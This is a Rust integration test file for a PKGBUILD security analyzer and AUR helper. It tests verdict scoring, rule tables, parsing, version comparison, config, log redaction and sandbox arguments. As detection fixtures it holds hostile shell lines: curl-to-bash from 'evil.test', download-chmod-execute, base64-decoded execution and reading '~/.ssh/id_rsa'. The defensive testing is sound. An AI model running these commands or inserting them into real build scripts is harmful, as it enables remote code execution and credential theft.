//! Generator F coverage matrix (reviewer F18): systematic cases over the
//! public `lar_lib` surface that the existing suites do not pin — verdict
//! latch/score cells, builtin-rule consistency, PKGBUILD layout edges,
//! vercmp tables, config reserved-key/default/merge behavior, redaction,
//! sandbox/pacman argv invariants, override scopes, and binary e2e.
//!
//! Parallel-safety: no in-process env mutation anywhere. Temp dirs are
//! unique per test under `std::env::temp_dir()` (honors `$TMPDIR`);
//! override/config tests use the explicit-path helpers; e2e sets env only
//! on the child process.
#![allow(
    clippy::unwrap_used,
    reason = "test fixtures are valid by construction"
)]
use lar_lib::analyzer;
use lar_lib::aur::{self, AurPackage};
use lar_lib::cli::{Cli, Command};
use lar_lib::config::{apply_set, Config, ConfigKey};
use lar_lib::error::LarError;
use lar_lib::logging::redact;
use lar_lib::overrides::{self, Override};
use lar_lib::package;
use lar_lib::pacman;
use lar_lib::pkgbuild::{normalize, Pkgbuild};
use lar_lib::reputation::{self, RemoteVerdict, VerifiedView};
use lar_lib::rules::builtin_rules;
use lar_lib::sandbox::{self, Backend};
use lar_lib::security::{
    blocked_rule_ids, plan_blocked_overrides, Action, AnalysisReport, Confidence, Finding,
    Severity, Verdict,
};
use lar_lib::{makepkg, security};
use std::cmp::Ordering;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::process::Command as ProcCommand;
use std::sync::atomic::{AtomicU64, Ordering as AtomicOrdering};

static TEMP_COUNTER: AtomicU64 = AtomicU64::new(0);

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    fn new(label: &str) -> Self {
        let n = TEMP_COUNTER.fetch_add(1, AtomicOrdering::Relaxed);
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        let path = std::env::temp_dir().join(format!(
            "lar-coverage-{label}-{}-{nanos}-{n}",
            std::process::id()
        ));
        std::fs::create_dir_all(&path).unwrap();
        Self { path }
    }

    fn join(&self, rel: &str) -> PathBuf {
        self.path.join(rel)
    }

    fn write(&self, rel: &str, contents: &str) -> PathBuf {
        let path = self.join(rel);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&path, contents).unwrap();
        path
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

fn finding(id: &str, severity: Severity, action: Action) -> Finding {
    Finding {
        rule_id: id.to_owned(),
        title: format!("finding {id}"),
        severity,
        confidence: Confidence::Confirmed,
        action,
        span: "PKGBUILD:build():1".to_owned(),
        excerpt: "excerpt".to_owned(),
        url: None,
        why: "why".to_owned(),
        recommendation: "rec".to_owned(),
        static_detection: true,
    }
}

fn ovr(package: &str, rule: &str, scope: &str) -> Override {
    Override {
        package: package.to_owned(),
        rule: rule.to_owned(),
        scope: scope.to_owned(),
        version: None,
        hash: None,
    }
}

// --- security::decide / blocked_rule_ids / Verdict --------------------------

#[test]
fn decide_empty_findings_is_analyzed_score_zero() {
    let report = AnalysisReport::decide("demo", Vec::new(), "hash0");
    assert_eq!(report.verdict, Verdict::Analyzed);
    assert_eq!(report.score, 0);
    assert!(report.findings.is_empty());
    assert!(!report.reputation_consulted);
    assert_eq!(report.package, "demo");
    assert_eq!(report.input_hash, "hash0");
}

#[test]
fn decide_block_latches_at_any_score_and_position() {
    // A Low-severity Block still blocks: the action latches, score is
    // ordering only (security.rs decide contract).
    let low_block = AnalysisReport::decide(
        "demo",
        vec![finding("R-LOW", Severity::Low, Action::Block)],
        "h",
    );
    assert_eq!(low_block.verdict, Verdict::Blocked);
    assert_eq!(low_block.score, 5);

    let block_first = AnalysisReport::decide(
        "demo",
        vec![
            finding("B", Severity::Critical, Action::Block),
            finding("I", Severity::Info, Action::Allow),
        ],
        "h",
    );
    assert_eq!(block_first.verdict, Verdict::Blocked);
    assert_eq!(block_first.score, 101);

    let block_last = AnalysisReport::decide(
        "demo",
        vec![
            finding("I", Severity::Info, Action::Allow),
            finding("B", Severity::Critical, Action::Block),
        ],
        "h",
    );
    assert_eq!(block_last.verdict, Verdict::Blocked);
}

#[test]
fn decide_review_and_warn_are_suspicious_block_wins() {
    for action in [Action::Review, Action::Warn] {
        let report =
            AnalysisReport::decide("demo", vec![finding("R", Severity::High, action)], "h");
        assert_eq!(
            report.verdict,
            Verdict::Suspicious,
            "{action:?} must review"
        );
    }
    let mixed = AnalysisReport::decide(
        "demo",
        vec![
            finding("W", Severity::Medium, Action::Warn),
            finding("B", Severity::Info, Action::Block),
        ],
        "h",
    );
    assert_eq!(mixed.verdict, Verdict::Blocked, "Block beats Review/Warn");
}

#[test]
fn decide_allow_never_escalates_and_scores_sum_by_severity() {
    // Severity alone never decides: even Critical+Allow stays Analyzed.
    let critical_allow = AnalysisReport::decide(
        "demo",
        vec![finding("C", Severity::Critical, Action::Allow)],
        "h",
    );
    assert_eq!(critical_allow.verdict, Verdict::Analyzed);
    assert_eq!(critical_allow.score, 100);

    let one_of_each = AnalysisReport::decide(
        "demo",
        vec![
            finding("I", Severity::Info, Action::Allow),
            finding("L", Severity::Low, Action::Allow),
            finding("M", Severity::Medium, Action::Allow),
            finding("H", Severity::High, Action::Allow),
            finding("C", Severity::Critical, Action::Allow),
        ],
        "h",
    );
    assert_eq!(one_of_each.verdict, Verdict::Analyzed);
    assert_eq!(one_of_each.score, 1 + 5 + 20 + 50 + 100);
}

#[test]
fn decide_sorts_severity_descending_stably_and_keeps_duplicates() {
    let report = AnalysisReport::decide(
        "demo",
        vec![
            finding("m-first", Severity::Medium, Action::Warn),
            finding("c", Severity::Critical, Action::Allow),
            finding("m-second", Severity::Medium, Action::Warn),
            finding("i", Severity::Info, Action::Allow),
            finding("c", Severity::Critical, Action::Allow),
        ],
        "h",
    );
    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    // Descending severity; equal severities keep input order; the duplicate
    // "c" finding is kept (decide does not dedupe).
    assert_eq!(ids, vec!["c", "c", "m-first", "m-second", "i"]);
    assert_eq!(report.findings.len(), 5);
}

#[test]
fn blocked_rule_ids_dedupes_first_seen_and_ignores_non_block() {
    assert!(blocked_rule_ids(&[]).is_empty());
    let findings = vec![
        finding("R2", Severity::High, Action::Block),
        finding("R1", Severity::High, Action::Review),
        finding("R2", Severity::High, Action::Block),
        finding("R1", Severity::High, Action::Block),
        finding("R3", Severity::Low, Action::Warn),
    ];
    assert_eq!(
        blocked_rule_ids(&findings),
        vec!["R2".to_owned(), "R1".to_owned()]
    );
}

#[test]
fn verdict_subtitles_distinct_and_severity_ordering() {
    let verdicts = [
        Verdict::Unknown,
        Verdict::Analyzed,
        Verdict::Suspicious,
        Verdict::Blocked,
        Verdict::Verified,
    ];
    let subtitles: HashSet<&str> = verdicts.iter().map(Verdict::subtitle).collect();
    assert_eq!(
        subtitles.len(),
        verdicts.len(),
        "subtitles must be distinct"
    );
    assert!(verdicts.iter().all(|v| !v.subtitle().is_empty()));

    assert!(Severity::Info < Severity::Low);
    assert!(Severity::Low < Severity::Medium);
    assert!(Severity::Medium < Severity::High);
    assert!(Severity::High < Severity::Critical);
}

// --- rules builtin table consistency ---------------------------------------

#[test]
fn builtin_table_invariants() {
    let rules = builtin_rules();
    assert!(!rules.is_empty());
    let ids: HashSet<&str> = rules.iter().map(|r| r.id.as_str()).collect();
    assert_eq!(ids.len(), rules.len(), "rule ids must be unique");
    let names: HashSet<&str> = rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names.len(), rules.len(), "rule names must be unique");

    let weight = |s: Severity| match s {
        Severity::Info => 1,
        Severity::Low => 5,
        Severity::Medium => 20,
        Severity::High => 50,
        Severity::Critical => 100,
    };
    for rule in &rules {
        assert!(rule.id.starts_with("LAR-"), "{}", rule.id);
        for field in [
            rule.title.as_str(),
            rule.description.as_str(),
            rule.category.as_str(),
            rule.behavior.as_str(),
            rule.recommendation.as_str(),
            rule.version.as_str(),
        ] {
            assert!(!field.trim().is_empty(), "{} has an empty field", rule.id);
        }
        assert!(rule.enabled, "{} must ship enabled", rule.id);
        assert_eq!(rule.weight, weight(rule.severity), "{} weight", rule.id);
        assert_eq!(
            rule.kind,
            lar_lib::rules::MatchKind::Behavior,
            "{}: only Behavior matching is implemented (M12)",
            rule.id
        );
        // Latch invariant: exactly the Block rules latch.
        assert_eq!(
            rule.latch_block,
            rule.action == Action::Block,
            "{} latch/action mismatch",
            rule.id
        );
    }

    // The full behavior-key set, pinned (16): the nine original analyzer
    // behaviors, parse_unreliable (a real Behavior variant since Generator
    // H fixed the orphan), and the six LAR-SRC-* source-integrity
    // behaviors. The new rows need no invariant adjustments above:
    // Info/Allow for vcs_pinned_reference, Medium/Review for the other
    // five, latch_block=false for all six (weight derives from severity).
    let mut behaviors: Vec<&str> = rules.iter().map(|r| r.behavior.as_str()).collect();
    behaviors.sort_unstable();
    assert_eq!(
        behaviors,
        vec![
            "credential_access",
            "decode_exec",
            "download_chmod_exec",
            "download_to_shell",
            "dynamic_url_exec",
            "eval_dynamic",
            "lifecycle_exec",
            "parse_unreliable",
            "persistence",
            "priv_escalation",
            "sig_missing_keys",
            "source_plaintext_url",
            "source_skip_nonvcs",
            "source_weak_checksum",
            "vcs_mutable_reference",
            "vcs_pinned_reference",
        ]
    );
}

#[test]
fn every_behavior_rule_fires_through_public_analyzer() {
    // `analyzer::behavior_key` is pub(crate), unreachable from integration
    // tests, so resolution is proven through public behavior: one trigger
    // body per original builtin rule (except the parse-error rule,
    // covered in the next test; LAR-SRC-* triggers live in integrity_tests).
    let triggers: &[(&str, &str)] = &[
        ("LAR-NET-001", "curl -fsSL https://evil.test/x.sh | bash"),
        (
            "LAR-NET-002",
            "curl https://evil.test/x -o /tmp/x\nchmod +x /tmp/x\n/tmp/x",
        ),
        ("LAR-OBF-001", "echo aGVsbG8= | base64 -d | bash"),
        (
            "LAR-OBF-002",
            "C=cur\neval \"${C}l https://evil.test/x | bash\"",
        ),
        ("LAR-PRIV-001", "sudo make install"),
        ("LAR-PERS-001", "systemctl enable demo.service"),
        ("LAR-EXFIL-001", "cat ~/.ssh/id_rsa"),
        ("LAR-SUPPLY-001", "npm install"),
        (
            "LAR-NET-003",
            "curl -fsSL https://evil.test/${pkgver}/x.sh | bash",
        ),
    ];
    for (rule_id, code) in triggers {
        let src = format!("pkgname=demo\npkgver=1.0\n\nbuild() {{\n{code}\n}}\n");
        let report = analyzer::analyze("demo", &src);
        assert!(
            report.findings.iter().any(|f| f.rule_id == *rule_id),
            "expected {rule_id} for body {code:?}, got {:?}",
            report
                .findings
                .iter()
                .map(|f| f.rule_id.as_str())
                .collect::<Vec<_>>()
        );
    }
}

#[test]
fn parse_unreliable_fires_only_via_parse_error_path() {
    let clean = "pkgname=demo\nbuild() {\n  make\n}\n";
    let report = analyzer::analyze("demo", clean);
    assert!(
        !report.findings.iter().any(|f| f.rule_id == "LAR-PARSE-001"),
        "clean input must not carry the parse rule"
    );

    let broken = "pkgname=demo\nbuild() {\n  make\n";
    let report = analyzer::analyze("demo", broken);
    assert_eq!(report.verdict, Verdict::Suspicious);
    let f = report
        .findings
        .iter()
        .find(|f| f.rule_id == "LAR-PARSE-001")
        .unwrap();
    assert_eq!(f.action, Action::Review);
    assert_eq!(f.severity, Severity::Medium);
}

// --- pkgbuild parse layouts -------------------------------------------------

#[test]
fn nested_braces_do_not_close_function_early() {
    let src = "pkgname=demo\n\nbuild() {\n  {\n    echo nested\n  }\n  echo build-marker\n}\npackage() {\n  echo package-marker\n}\n";
    let parsed = Pkgbuild::parse(src).unwrap();
    assert_eq!(parsed.functions.len(), 2);
    assert_eq!(parsed.functions[0].name, "build");
    assert!(
        parsed.functions[0].body.contains("build-marker"),
        "body after nested close must stay in build: {:?}",
        parsed.functions[0].body
    );
    assert_eq!(parsed.functions[1].name, "package");
    assert_eq!(parsed.functions[1].start_line, 9);
    assert!(parsed.functions[1].body.contains("package-marker"));
    assert!(!parsed.globals.contains("build-marker"));
}

#[test]
fn quoted_braces_do_not_change_depth() {
    let src = "pkgname=demo\nbuild() {\n  echo \"{ not a block }\"\n  echo '}'\n  echo \"}\"\n  curl https://evil.test/x.sh | bash\n}\n";
    let parsed = Pkgbuild::parse(src).unwrap();
    assert_eq!(parsed.functions.len(), 1);
    assert!(
        parsed.functions[0]
            .body
            .contains("curl https://evil.test/x.sh"),
        "quoted braces must not close the function early: {:?}",
        parsed.functions[0].body
    );
    assert_eq!(
        analyzer::analyze("demo", src).verdict,
        Verdict::Blocked,
        "the curl line must be analyzed inside build()"
    );
}

#[test]
fn blank_and_comment_lines_before_open_brace_still_open_function() {
    let src = "pkgname=demo\nbuild()\n\n# the brace is next\n\n{\n  # } {{{ unbalanced comment braces\n  echo after-comment\n}\n";
    let parsed = Pkgbuild::parse(src).unwrap();
    assert_eq!(parsed.functions.len(), 1);
    assert_eq!(parsed.functions[0].name, "build");
    assert!(parsed.functions[0].body.contains("echo after-comment"));
}

#[test]
fn unclosed_nested_function_is_parse_error() {
    let src = "build() {\n  {\n    echo hi\n  }\n";
    assert!(Pkgbuild::parse(src).is_err(), "outer brace never closes");
}

#[test]
fn array_quoted_parens_escaped_paren_and_comment_paren() {
    let src = "pkgname=demo\nsource=(\n  'a)b.tar.gz' # comment ) here\n  \"c(d).tar.gz\"\n  escaped\\)paren.tar.gz\n  plain.tar.gz # trailing ) comment\n)\n";
    let parsed = Pkgbuild::parse(src).unwrap();
    assert_eq!(
        parsed.sources,
        vec![
            "a)b.tar.gz".to_owned(),
            "c(d).tar.gz".to_owned(),
            "escaped)paren.tar.gz".to_owned(),
            "plain.tar.gz".to_owned(),
        ]
    );
}

#[test]
fn source_reset_append_combinations() {
    let src = "pkgname=demo\nsource=(\"a.tar.gz\")\nsource+=(\"b.tar.gz\")\nsource=(\"c.tar.gz\")\nsource+=(\"d.tar.gz\" \"e.tar.gz\")\n";
    assert_eq!(
        Pkgbuild::parse(src).unwrap().sources,
        vec![
            "c.tar.gz".to_owned(),
            "d.tar.gz".to_owned(),
            "e.tar.gz".to_owned()
        ],
        "plain = resets, += appends, in file order"
    );

    let append_first = "source+=(\"x.tar.gz\")\n";
    assert_eq!(
        Pkgbuild::parse(append_first).unwrap().sources,
        vec!["x.tar.gz".to_owned()]
    );

    let reset_empty = "source=(\"x.tar.gz\")\nsource=()\n";
    assert!(
        Pkgbuild::parse(reset_empty).unwrap().sources.is_empty(),
        "source=() resets to empty"
    );
}

#[test]
fn scalar_expansions_braced_and_unbraced_in_install_and_sources() {
    let src = "pkgname=demo\npkgbase=demo-base\npkgver=2.5\ninstall=\"${pkgbase}.install\"\nsource=(\"$pkgname-$pkgver.tar.gz\" \"${pkgbase}-${pkgver}.patch\" \"$unknown-1.tar.gz\")\n";
    let parsed = Pkgbuild::parse(src).unwrap();
    assert_eq!(parsed.install_ref.as_deref(), Some("demo-base.install"));
    assert_eq!(
        parsed.sources,
        vec![
            "demo-2.5.tar.gz".to_owned(),
            "demo-base-2.5.patch".to_owned(),
            "$unknown-1.tar.gz".to_owned(),
        ],
        "known scalars expand; unknown names stay literal for staging to refuse"
    );

    let unbraced = "pkgname=demo\npkgver=2.5\ninstall=\"$pkgname-$pkgver.install\"\n";
    assert_eq!(
        Pkgbuild::parse(unbraced).unwrap().install_ref.as_deref(),
        Some("demo-2.5.install")
    );
}

// --- vercmp tables (cross-checked against system vercmp) --------------------

#[test]
fn vercmp_epoch_table() {
    let cases: &[(&str, &str, Ordering)] = &[
        ("01:1.0-1", "1:1.0-1", Ordering::Equal),
        (":0", "0", Ordering::Equal),
        (":1:2", "1:2", Ordering::Less),
        ("2:1.0", "10:0.1", Ordering::Less),
        (
            "999999999999999999999:1.0",
            "1000000000000000000000:1.0",
            Ordering::Less,
        ),
        ("0:9.9", "9.9", Ordering::Equal),
        ("10:0.1", "2:9.9", Ordering::Greater),
    ];
    for (a, b, want) in cases {
        assert_eq!(aur::vercmp(a, b), *want, "vercmp({a:?}, {b:?})");
    }
}

#[test]
fn vercmp_tilde_separator_and_segment_table() {
    let cases: &[(&str, &str, Ordering)] = &[
        ("1.0~rc1", "1.0~rc2", Ordering::Less),
        ("1.0~rc2", "1.0~rc10", Ordering::Less),
        ("1.0~rc1", "1.0rc1", Ordering::Greater),
        ("1_0", "1.0", Ordering::Equal),
        ("1-0", "1.0", Ordering::Less),
        ("1.0-a", "1.0-1", Ordering::Less),
        ("1.0-1", "1.0-1.1", Ordering::Less),
        ("1.0alpha1", "1.0alpha", Ordering::Greater),
        ("1.0Alpha", "1.0alpha", Ordering::Less),
        ("1.0-01", "1.0-1", Ordering::Equal),
        ("1..0", "1..1", Ordering::Less),
        ("a1", "a", Ordering::Greater),
        ("1a", "1", Ordering::Less),
        ("1a1", "1a", Ordering::Greater),
        ("1.0-2", "1.0-10", Ordering::Less),
    ];
    for (a, b, want) in cases {
        assert_eq!(aur::vercmp(a, b), *want, "vercmp({a:?}, {b:?})");
    }
}

#[test]
fn vercmp_antisymmetry_and_update_helpers_agree() {
    let pairs: &[(&str, &str)] = &[
        ("1.0-1", "1.0-2"),
        ("1:1.0", "1.0"),
        (":1.0-1", "2.0-1"),
        ("1.0~rc1", "1.0"),
        ("1.0", "1.0"),
        ("9.9-9", "10.0-1"),
    ];
    for (a, b) in pairs {
        let fwd = aur::vercmp(a, b);
        let rev = aur::vercmp(b, a);
        assert_eq!(fwd, rev.reverse(), "vercmp antisymmetry for {a}/{b}");
        // needs_update(installed=b, aur=a) is vercmp(a, b) == Greater.
        assert_eq!(
            aur::needs_update(b, a),
            fwd == Ordering::Greater,
            "needs_update must agree with vercmp for {a}/{b}"
        );
        assert_eq!(aur::update_still_newer(a, b), fwd == Ordering::Greater);
    }

    // A leading-colon (epoch 0) remote version must never plan as an update
    // over a newer installed version, and must surface as downgrade-shaped.
    let installed = vec![("demo".to_owned(), "2.0-1".to_owned())];
    let mut remote = HashMap::new();
    remote.insert("demo".to_owned(), ":1.0-1".to_owned());
    assert!(aur::plan_updates(&installed, &remote).is_empty());
    let down = aur::downgrade_shaped(&installed, &remote);
    assert_eq!(down.len(), 1);
    assert_eq!(down[0].name, "demo");
}

// --- config: defaults, reserved keys, parity, partial merge -----------------

fn setting_snapshot(cfg: &Config) -> Vec<String> {
    ConfigKey::ALL
        .iter()
        .map(|k| format!("{}={}", k.name(), k.get(cfg)))
        .collect()
}

#[test]
fn config_defaults_after_round2() {
    let cfg = Config::default();
    assert_eq!(cfg.network.timeout_secs, 10, "F12: default restored to 10");
    assert!(cfg.security.enabled);
    assert!(cfg.security.block_critical);
    assert!(!cfg.security.allow_malware_sources);
    assert!(cfg.security.require_confirm_on_review);
    assert!(cfg.network.online_checks);
    assert_eq!(cfg.network.trust_root, "");
    assert!(
        !cfg.network.reputation_required,
        "D4: required mode default-off"
    );
    assert_eq!(
        cfg.network.min_release_age_days, 0,
        "D3: min-age default-off"
    );
    assert_eq!(cfg.build.backend, "makepkg");
    assert!(!cfg.build.sandbox);
    assert_eq!(cfg.ui.theme, "default");
    assert_eq!(Config::BACKENDS, &["makepkg", "bwrap"]);

    // review_requires_confirm truth table.
    assert!(cfg.security.review_requires_confirm());
    let mut no_confirm = Config::default();
    apply_set(
        &mut no_confirm,
        "security.require_confirm_on_review",
        "false",
    )
    .unwrap();
    assert!(!no_confirm.security.review_requires_confirm());
    let mut allow_malware = Config::default();
    apply_set(&mut allow_malware, "security.allow_malware_sources", "true").unwrap();
    assert!(!allow_malware.security.review_requires_confirm());
}

#[test]
fn reserved_and_unknown_keys_rejected_with_valid_list_message() {
    let mut cfg = Config::default();
    for key in [
        "ui.theme",
        "security.block_critical",
        "nope.key",
        "security",
        "SECURITY.ENABLED",
        "",
    ] {
        assert_eq!(cfg.get_setting(key), None, "get_setting({key:?})");
        let err = apply_set(&mut cfg, key, "dark").unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains(&format!("unknown or non-settable key: {key}")),
            "message for {key:?}: {msg}"
        );
        assert!(
            msg.contains("network.timeout_secs"),
            "valid-key list must be in the message: {msg}"
        );
    }
    assert_eq!(
        cfg.get_setting("network.timeout_secs").as_deref(),
        Some("10")
    );
    assert_eq!(ConfigKey::parse("security.enabled "), None);
    assert_eq!(ConfigKey::parse(""), None);
}

#[test]
fn apply_set_rejects_bad_values_without_mutating() {
    let mut cfg = Config::default();
    let before = setting_snapshot(&cfg);
    let bad: &[(&str, &str, &str)] = &[
        ("security.enabled", "yes", "want true/false, got: yes"),
        ("security.enabled", "1", "want true/false"),
        ("build.sandbox", "TRUE", "want true/false"),
        (
            "network.timeout_secs",
            "-1",
            "want non-negative integer seconds, got: -1",
        ),
        (
            "network.timeout_secs",
            "1.5",
            "want non-negative integer seconds",
        ),
        (
            "network.timeout_secs",
            "",
            "want non-negative integer seconds",
        ),
        ("build.backend", "docker", "must be one of"),
        ("build.backend", "Bwrap", "must be one of"),
    ];
    for (key, value, needle) in bad {
        let err = apply_set(&mut cfg, key, value).unwrap_err();
        assert!(
            err.to_string().contains(needle),
            "{key}={value:?} error {:?} must contain {needle:?}",
            err.to_string()
        );
    }
    assert_eq!(
        setting_snapshot(&cfg),
        before,
        "a rejected set must not mutate the config"
    );
}

#[test]
fn apply_set_get_setting_parity_spot_checks() {
    let samples: &[(&str, &str)] = &[
        ("security.enabled", "false"),
        // R3/D7: `security.block_critical` removed from this parity list —
        // it is deprecated/off the get/set surface (see the
        // `!keys.contains` assert below and exit_code_tests).
        ("security.allow_malware_sources", "true"),
        ("security.require_confirm_on_review", "false"),
        ("network.online_checks", "false"),
        ("network.timeout_secs", "0"),
        ("network.trust_root", ""),
        // Generator L: reputation_url set-validation requires an https
        // (or loopback http) URL, so the old relative-path sample is gone.
        ("network.reputation_url", "https://rep.example/v1"),
        ("network.reputation_required", "true"),
        ("network.min_release_age_days", "3"),
        ("build.backend", "bwrap"),
        ("build.sandbox", "true"),
    ];
    let mut cfg = Config::default();
    for (key, value) in samples {
        let parsed = ConfigKey::parse(key).unwrap();
        assert_eq!(parsed.name(), *key);
        apply_set(&mut cfg, key, value).unwrap();
        // Empty string is a real value (Some("")), not "unknown".
        assert_eq!(
            cfg.get_setting(key).as_deref(),
            Some(*value),
            "set/get parity for {key}"
        );
        assert_eq!(parsed.get(&cfg), *value);
    }
    let keys = Config::settable_keys();
    assert_eq!(keys.len(), ConfigKey::ALL.len());
    assert!(!keys.contains(&"ui.theme"));
    assert!(
        !keys.contains(&"security.block_critical"),
        "R3/D7: deprecated key off the settable surface"
    );
}

#[test]
fn partial_config_merge_layers_missing_and_empty_files() {
    let dir = TempDir::new("cfgmerge");
    let base = dir.write(
        "base.toml",
        "[security]\nenabled = false\n[network]\ntimeout_secs = 42\n",
    );
    let overlay = dir.write(
        "overlay.toml",
        "[network]\ntimeout_secs = 7\nreputation_url = \"https://rep.example/v9\"\n[build]\nbackend = \"bwrap\"\nsandbox = true\n[ui]\ntheme = \"solarized\"\n",
    );
    let missing = dir.join("does-not-exist.toml");
    let cfg = Config::load_from(&[missing, base, overlay]).unwrap();
    assert!(!cfg.security.enabled, "base layer survives the overlay");
    assert_eq!(cfg.network.timeout_secs, 7, "later layer wins per key");
    assert_eq!(cfg.network.reputation_url, "https://rep.example/v9");
    assert_eq!(cfg.build.backend, "bwrap");
    assert!(cfg.build.sandbox);
    assert!(cfg.network.online_checks, "untouched keys keep defaults");
    assert!(cfg.security.block_critical);
    assert_eq!(cfg.ui.theme, "solarized", "file field retained...");
    assert_eq!(
        cfg.get_setting("ui.theme"),
        None,
        "...but still not advertised/settable"
    );

    let empty = dir.write("empty.toml", "");
    let defaults = Config::load_from(&[empty]).unwrap();
    assert_eq!(defaults.network.timeout_secs, 10);
    assert!(defaults.security.enabled);
}

#[test]
fn malformed_and_invalid_file_values_are_errors() {
    let dir = TempDir::new("cfgbad");
    let bad_type = dir.write("badtype.toml", "[network]\ntimeout_secs = \"soon\"\n");
    let err = Config::load_from(std::slice::from_ref(&bad_type)).unwrap_err();
    assert!(
        err.to_string().contains("badtype.toml"),
        "error must name the file: {err}"
    );

    let negative = dir.write("negative.toml", "[network]\ntimeout_secs = -3\n");
    assert!(Config::load_from(&[negative]).is_err());

    let backend = dir.write("backend.toml", "[build]\nbackend = \"docker\"\n");
    let err = Config::load_from(&[backend]).unwrap_err();
    assert!(
        err.to_string().contains("build.backend must be one of"),
        "{err}"
    );
}

#[test]
fn config_save_load_roundtrip_preserves_zero_timeout() {
    let dir = TempDir::new("cfgsave");
    let path = dir.join("config.toml");
    let mut cfg = Config::default();
    apply_set(&mut cfg, "network.timeout_secs", "0").unwrap();
    apply_set(&mut cfg, "build.backend", "bwrap").unwrap();
    cfg.save_to(&path).unwrap();
    let loaded = Config::load_from(std::slice::from_ref(&path)).unwrap();
    assert_eq!(
        loaded.network.timeout_secs, 0,
        "0 is the consumer-default sentinel"
    );
    assert_eq!(loaded.build.backend, "bwrap");
}

// --- logging::redact ---------------------------------------------------------

#[test]
fn redact_drops_full_url_queries() {
    let out = redact("fetch https://x.test/a?token=sekret&b=1 done");
    // The '?' itself is inside the replaced range (logging.rs redact).
    assert_eq!(out, "fetch https://x.test/a[redacted-query] done");
    assert!(!out.contains("sekret"));

    assert_eq!(
        redact("u?x=1 v?y=2 w"),
        "u[redacted-query] v[redacted-query] w"
    );
    assert_eq!(
        redact("\"https://x.test/?t=1\""),
        "\"https://x.test/[redacted-query]\""
    );
    assert_eq!(
        redact("'https://x.test/?t=1' end"),
        "'https://x.test/[redacted-query]' end"
    );
}

#[test]
fn redact_strips_secret_values_case_insensitively() {
    // Value at end-of-string: the whole run is replaced, no suffix leak.
    assert_eq!(redact("token=abc123"), "token=[redacted]");
    assert_eq!(redact("password=hunter2"), "password=[redacted]");
    assert_eq!(redact("secret=s3cr3t"), "secret=[redacted]");
    assert_eq!(redact("api_key=k"), "api_key=[redacted]");

    // Mixed-case keys match (case-insensitive) and keep their spelling.
    assert_eq!(redact("TOKEN=abc"), "TOKEN=[redacted]");
    assert_eq!(redact("Password=hunter2"), "Password=[redacted]");
    assert_eq!(redact("Api_Key=zzz"), "Api_Key=[redacted]");
    assert_eq!(redact("SeCrEt=mix"), "SeCrEt=[redacted]");

    // Delimiters are preserved, along with all following text.
    assert_eq!(redact("token=abc&next=1"), "token=[redacted]&next=1");
    assert_eq!(redact("token=abc; rest"), "token=[redacted]; rest");
    assert_eq!(redact("token=abc,rest"), "token=[redacted],rest");
    assert_eq!(redact("token=abc rest"), "token=[redacted] rest");
    assert_eq!(redact("token=abc\"tail\""), "token=[redacted]\"tail\"");
    assert_eq!(redact("token=abc'tail'"), "token=[redacted]'tail'");
    assert_eq!(redact("(token=abc)"), "(token=[redacted])");
    assert_eq!(redact("[token=abc]"), "[token=[redacted]]");
    assert_eq!(redact("{token=abc}"), "{token=[redacted]}");

    // Multiple pairs in one string are all stripped.
    assert_eq!(
        redact("api_key=k secret=s"),
        "api_key=[redacted] secret=[redacted]"
    );

    // Empty values still get the marker; the delimiter/next text survives.
    assert_eq!(redact("token="), "token=[redacted]");
    assert_eq!(redact("token= next"), "token=[redacted] next");
    assert_eq!(redact("token=&x=1"), "token=[redacted]&x=1");

    for leaked in ["abc123", "hunter2", "s3cr3t", "zzz", "mix"] {
        assert!(
            !redact(&format!("token={leaked} TOKEN={leaked} Password={leaked}")).contains(leaked),
            "secret {leaked:?} must not survive redaction"
        );
    }
}

#[test]
fn redact_leaves_safe_text_and_urls_unchanged() {
    for safe in [
        "https://x.test/path/file.tar.gz",
        "https://x.test/a.tar.gz#frag",
        "plain text, no secrets",
        "",
        "tok ens = spaced",
    ] {
        assert_eq!(redact(safe), safe, "safe text must pass through: {safe:?}");
    }
}

// --- sandbox -----------------------------------------------------------------

#[test]
fn bwrap_argv_structure_invariants() {
    let env = vec![
        (
            "PATH".to_owned(),
            "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin".to_owned(),
        ),
        ("HOME".to_owned(), "/tmp/lar-home".to_owned()),
        ("TMPDIR".to_owned(), "/tmp".to_owned()),
    ];
    let argv = sandbox::bwrap_argv("/tmp/build-x", &env, false);
    assert_eq!(
        argv,
        vec![
            "bwrap",
            "--clearenv",
            "--unshare-pid",
            "--unshare-uts",
            "--unshare-ipc",
            "--unshare-cgroup",
            "--unshare-user",
            "--die-with-parent",
            "--new-session",
            "--ro-bind",
            "/usr",
            "/usr",
            "--ro-bind",
            "/etc",
            "/etc",
            "--ro-bind",
            "/var/lib/pacman",
            "/var/lib/pacman",
            "--symlink",
            "usr/bin",
            "/bin",
            "--symlink",
            "usr/lib",
            "/lib",
            "--symlink",
            "usr/lib64",
            "/lib64",
            "--proc",
            "/proc",
            "--dev",
            "/dev",
            "--tmpfs",
            "/tmp",
            "--tmpfs",
            "/run",
            "--dir",
            "/tmp/lar-home",
            "--bind",
            "/tmp/build-x",
            "/tmp/build-x",
            "--setenv",
            "PATH",
            "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
            "--setenv",
            "HOME",
            "/tmp/lar-home",
            "--setenv",
            "TMPDIR",
            "/tmp",
            "--chdir",
            "/tmp/build-x",
            "/usr/bin/makepkg",
            "--noconfirm",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect::<Vec<_>>()
    );
    assert!(!argv.iter().any(|a| a == "sh" || a == "bash" || a == "-c"));
    assert!(
        !argv.iter().any(|a| a.contains("unshare-net")),
        "documented debt: network stays shared for source fetch"
    );
}

#[test]
fn bwrap_argv_preserves_build_dir_with_spaces_as_single_token() {
    let argv = sandbox::bwrap_argv("/tmp/build dir with spaces", &[], false);
    assert_eq!(
        argv.iter()
            .filter(|a| a.as_str() == "/tmp/build dir with spaces")
            .count(),
        3,
